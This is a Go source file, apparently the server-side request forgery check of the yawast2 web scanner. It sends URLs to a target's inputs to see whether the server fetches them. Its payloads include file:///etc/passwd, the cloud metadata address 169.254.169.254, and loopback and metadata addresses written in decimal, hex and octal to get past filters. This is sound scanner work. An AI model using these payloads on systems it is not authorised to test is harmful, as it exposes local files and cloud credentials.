package ssrf

import (
	"context"
	"errors"
	"html"
	"net"
	"net/url"
	"regexp"
	"strconv"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/facts"
	"github.com/adcaudill/yawast2/internal/httpx"
	"github.com/adcaudill/yawast2/internal/inject"
	"github.com/adcaudill/yawast2/pkg/finding"
)

const ruleMetadata = "inject.ssrf.cloud-metadata"

// localFiles are files every system of a kind has, by file: URL.
var localFiles = []struct {
	name, url string
	has       *regexp.Regexp
}{
	{"/etc/passwd", "file:///etc/passwd", regexp.MustCompile(`root:[^:\n]*:0:0:`)},
	{"win.ini", "file:///c:/windows/win.ini", regexp.MustCompile(`(?i)\[fonts\]|for 16-bit app support`)},
}

// connRefused are the messages of HTTP clients that tried to connect to a
// closed port: the server made the request, whatever it shows of it.
var connRefused = regexp.MustCompile(`(?i)connection refused|ECONNREFUSED|cURL error 7|Failed to connect to|couldn't connect to host|` +
	`No connection could be made because the target machine actively refused|Errno 111|connect\(\) failed|java\.net\.ConnectException|` +
	// WebLogic's SOAP client (UDDI Explorer's operator=, CVE-2014-4210).
	`could not connect over HTTP to server`)

// loopbackForms are other ways to write 127.0.0.1, for a filter that
// refuses the usual ones.
var loopbackForms = []struct{ name, host string }{
	{"short", "127.1"},
	{"decimal", "2130706433"},
	{"hexadecimal", "0x7f000001"},
	{"IPv6", "[::1]"},
	{"zero", "0"},
}

// canary is a page of the target and the text that tells it: its title,
// which the page the input is on doesn't show.
type canary struct {
	page *url.URL
	text string
}

var titleRe = regexp.MustCompile(`(?is)<title[^>]*>\s*([^<]{6,120}?)\s*</title>`)

// canaries returns the target's pages with titles of their own: the root
// first, then the pages crawled.
func canaries(env *engine.Env) []canary {
	var out []canary
	seen := map[string]bool{}
	add := func(ex *httpx.Exchange) {
		if ex == nil || ex.Response == nil || ex.Response.StatusCode != 200 || len(out) >= 3 {
			return
		}
		m := titleRe.FindSubmatch(ex.Body)
		if m == nil {
			return
		}
		t := html.UnescapeString(strings.TrimSpace(string(m[1])))
		if seen[t] {
			return
		}
		seen[t] = true
		out = append(out, canary{page: ex.Request.URL, text: t})
	}
	if root, ok := engine.Get(env.KB, facts.Root); ok {
		add(root)
	}
	for _, ex := range facts.SortedPages(env.KB) {
		add(ex)
	}
	return out
}

// inband gives a point that holds a URL the URLs whose content only a
// server that fetched them could show: one of the target's own pages
// (directly, and through the loopback address, as the server itself sees
// it), a local file, a cloud's metadata index, and a closed port on the
// loopback address (whose connection error shows the request was made).
// Each must show what the original value and a URL that can't be fetched
// don't.
func inband(ctx context.Context, env *engine.Env, p inject.Point, cans []canary) {
	t := &inbandTester{env: env, p: p}
	if !t.setUp(ctx) {
		return
	}
	t.metadata(ctx)
	if f := t.content(ctx, cans); f != nil {
		env.Emit(*f)
		return
	}
	if f := t.connectionError(ctx); f != nil {
		env.Emit(*f)
	}
}

type inbandTester struct {
	env           *engine.Env
	p             inject.Point
	base, control string // the bodies for the original value, and for a URL that can't be fetched
	// stalled is set when a fetch through the point timed out: the server
	// waits on an address that doesn't answer (its own socket timeout,
	// often a minute), and holds what it holds meanwhile (PHP's session
	// lock: every request of the scan's session queues behind it). The
	// other unreachable addresses would do the same, so they aren't sent.
	stalled bool
}

func (t *inbandTester) send(ctx context.Context, value string) (*httpx.Exchange, error) {
	req, err := t.p.Build(ctx, value, inject.Replace)
	if err != nil {
		return nil, err
	}
	ex, err := t.env.HTTP.Do(req)
	if err != nil {
		var ne net.Error
		if errors.As(err, &ne) && ne.Timeout() && !t.stalled {
			t.stalled = true
			t.env.Note("stopped sending " + t.p.Name + " at " + t.p.URL.Path + " addresses that may not answer (cloud metadata): " +
				"the server didn't answer a fetch of " + value + " in time, and waits on each such address while it holds " +
				"the session")
		}
		return nil, err
	}
	// A redirect to the URL given (BookStack's dark-mode toggle returns to
	// the page its form names) sends the browser there; the server fetched
	// nothing. The redirect is the answer, not the page it leads to.
	if loc := ex.Response.Header.Get("Location"); loc != "" && ex.Response.StatusCode >= 300 && ex.Response.StatusCode < 400 {
		if to, err := ex.Request.URL.Parse(loc); err == nil && sameURL(to, value) {
			return ex, nil
		}
	}
	return inject.Landing(ctx, t.env.HTTP, ex), nil
}

// sameURL reports whether u is the URL value names.
func sameURL(u *url.URL, value string) bool {
	v, err := url.Parse(value)
	return err == nil && strings.EqualFold(u.Host, v.Host) && strings.TrimSuffix(u.Path, "/") == strings.TrimSuffix(v.Path, "/") &&
		u.RawQuery == v.RawQuery
}

func (t *inbandTester) setUp(ctx context.Context) bool {
	req, err := t.p.Baseline(ctx)
	if err != nil {
		return false
	}
	b, err := t.env.HTTP.Do(req)
	if err != nil {
		return false
	}
	c, err := t.send(ctx, "http://yw"+strings.ToLower(inject.Letters(10))+".invalid/")
	if err != nil {
		return false
	}
	t.base, t.control = string(b.Body), string(c.Body)
	return true
}

// shows reports whether body has what neither the original value's nor the
// control's response has.
func (t *inbandTester) shows(body string, re *regexp.Regexp) bool {
	return re.MatchString(body) && !re.MatchString(t.base) && !re.MatchString(t.control)
}

func (t *inbandTester) location() finding.Location {
	return finding.Location{URL: t.p.URL.String(), Method: t.p.Method, Parameter: t.p.Name, ParameterIn: string(t.p.Location)}
}

func (t *inbandTester) finding(rule string, conf finding.Confidence, ex *httpx.Exchange, payload, highlight string, data map[string]string) *finding.Finding {
	ev := ex.Evidence()
	ev.Payload = payload
	ev.Highlight = highlight
	ev.Data = data
	return &finding.Finding{RuleID: rule, Confidence: conf, Location: t.location(), Evidence: ev}
}

// metadataForms are other ways to write 169.254.169.254, for a filter that
// refuses the usual one.
var metadataForms = []struct{ name, host string }{
	{"decimal", "2852039166"},
	{"hexadecimal", "0xa9fea9fe"},
	{"octal", "0251.0376.0251.0376"},
	{"IPv6-mapped", "[::ffff:a9fe:a9fe]"},
	{"short", "169.254.43518"},
}

// metadata asks for each cloud's metadata index, and AWS's with the
// address written other ways.
func (t *inbandTester) metadata(ctx context.Context) {
	try := func(m inject.MetadataService, u, form string) bool {
		ex, err := t.send(ctx, u)
		if err != nil {
			return false
		}
		body := string(ex.Body)
		for _, re := range m.Has {
			if !t.shows(body, re) {
				return false
			}
		}
		data := map[string]string{"provider": m.Provider, "how": "the response holds the cloud's instance metadata index"}
		if form != "" {
			data["technique"] = "address written " + form
			data["how"] += ", fetched by its address written " + form + ", past whatever refuses 169.254.169.254"
		}
		t.env.Emit(*t.finding(ruleMetadata, finding.ConfidenceCertain, ex, u, m.Has[0].FindString(body), data))
		return true
	}
	for _, m := range inject.MetadataServices {
		if ctx.Err() != nil || t.stalled {
			return
		}
		if try(m, m.URL, "") {
			return
		}
	}
	aws := inject.MetadataServices[0]
	for _, f := range metadataForms {
		if ctx.Err() != nil || t.stalled {
			return
		}
		if try(aws, strings.Replace(aws.URL, "169.254.169.254", f.host, 1), f.name) {
			return
		}
	}
}

// content asks for what only a fetch shows: a local file, the target's own
// page, and that page through the loopback address (with other ways to
// write it, if the usual ones are refused).
func (t *inbandTester) content(ctx context.Context, cans []canary) *finding.Finding {
	for _, lf := range localFiles {
		if ex, err := t.send(ctx, lf.url); err == nil && t.shows(string(ex.Body), lf.has) {
			return t.finding(rule, finding.ConfidenceCertain, ex, lf.url, lf.has.FindString(string(ex.Body)),
				map[string]string{"technique": "file", "file": lf.name, "how": "the response holds the local file the file: URL names"})
		}
	}
	for _, c := range cans {
		re := regexp.MustCompile(regexp.QuoteMeta(html.EscapeString(c.text)) + "|" + regexp.QuoteMeta(c.text))
		if re.MatchString(t.base) || re.MatchString(t.control) {
			continue // the page shows it anyway
		}
		if ex, err := t.send(ctx, c.page.String()); err == nil && t.shows(string(ex.Body), re) {
			return t.finding(rule, finding.ConfidenceCertain, ex, c.page.String(), c.text,
				map[string]string{"technique": "the target's own page", "fetched": c.page.String(),
					"how": "the response holds the title of another of the target's pages, which the URL named"})
		}
		// The server sees itself at the loopback address, on the port it
		// listens on: the target's, or (behind a proxy, in a container)
		// a common one.
		port := c.page.Port()
		var loops []string
		seenLoop := map[string]bool{}
		addLoop := func(u string) {
			if !seenLoop[u] {
				seenLoop[u] = true
				loops = append(loops, u)
			}
		}
		if port != "" {
			addLoop(c.page.Scheme + "://127.0.0.1:" + port + c.page.RequestURI())
			addLoop(c.page.Scheme + "://localhost:" + port + c.page.RequestURI())
		}
		addLoop("http://127.0.0.1" + c.page.RequestURI())
		addLoop("http://localhost" + c.page.RequestURI())
		for _, pt := range internalPorts {
			addLoop("http://127.0.0.1:" + pt + c.page.RequestURI())
		}
		for _, u := range loops {
			if ex, err := t.send(ctx, u); err == nil && t.shows(string(ex.Body), re) {
				return t.finding(rule, finding.ConfidenceCertain, ex, u, c.text,
					map[string]string{"technique": "loopback", "fetched": u,
						"how": "the response holds the target's page fetched through the loopback address: the server reaches its own internal interfaces"})
			}
		}
		// The usual loopback forms refused: other ways to write it.
		for _, lf := range loopbackForms {
			hp := lf.host
			if port != "" {
				hp += ":" + port
			}
			u := c.page.Scheme + "://" + hp + c.page.RequestURI()
			if ex, err := t.send(ctx, u); err == nil && t.shows(string(ex.Body), re) {
				return t.finding(rule, finding.ConfidenceCertain, ex, u, c.text,
					map[string]string{"technique": "loopback (" + lf.name + ")", "fetched": u,
						"how": "the response holds the target's page fetched through the loopback address written as " + lf.host +
							", past whatever refuses 127.0.0.1 and localhost"})
			}
		}
		break // one page is enough
	}
	// An outside page whose text is known: the server fetches URLs, even
	// where it can't reach itself.
	if !inject.OutsidePage.Has.MatchString(t.base) && !inject.OutsidePage.Has.MatchString(t.control) {
		if ex, err := t.send(ctx, inject.OutsidePage.URL); err == nil && t.shows(string(ex.Body), inject.OutsidePage.Has) {
			return t.finding(rule, finding.ConfidenceCertain, ex, inject.OutsidePage.URL, inject.OutsidePage.Has.FindString(string(ex.Body)),
				map[string]string{"technique": "an outside page", "fetched": inject.OutsidePage.URL,
					"how": "the response holds the text of the outside page the URL named (IANA's example domain)"})
		}
	}
	return nil
}

// internalPorts are the ports an application commonly listens on behind a
// proxy or in a container.
var internalPorts = []string{"8080", "8000", "3000", "5000", "8888"}

// connectionError asks for a closed port on the loopback address: an HTTP
// client's connection error shows the server made the request.
func (t *inbandTester) connectionError(ctx context.Context) *finding.Finding {
	u := "http://127.0.0.1:" + strconv.Itoa(1) + "/"
	ex, err := t.send(ctx, u)
	if err != nil || !t.shows(string(ex.Body), connRefused) {
		return nil
	}
	return t.finding(rule, finding.ConfidenceFirm, ex, u, connRefused.FindString(string(ex.Body)),
		map[string]string{"technique": "connection error",
			"how": "the response holds an HTTP client's error connecting to a closed port on the loopback address: the server tried to fetch the URL"})
}
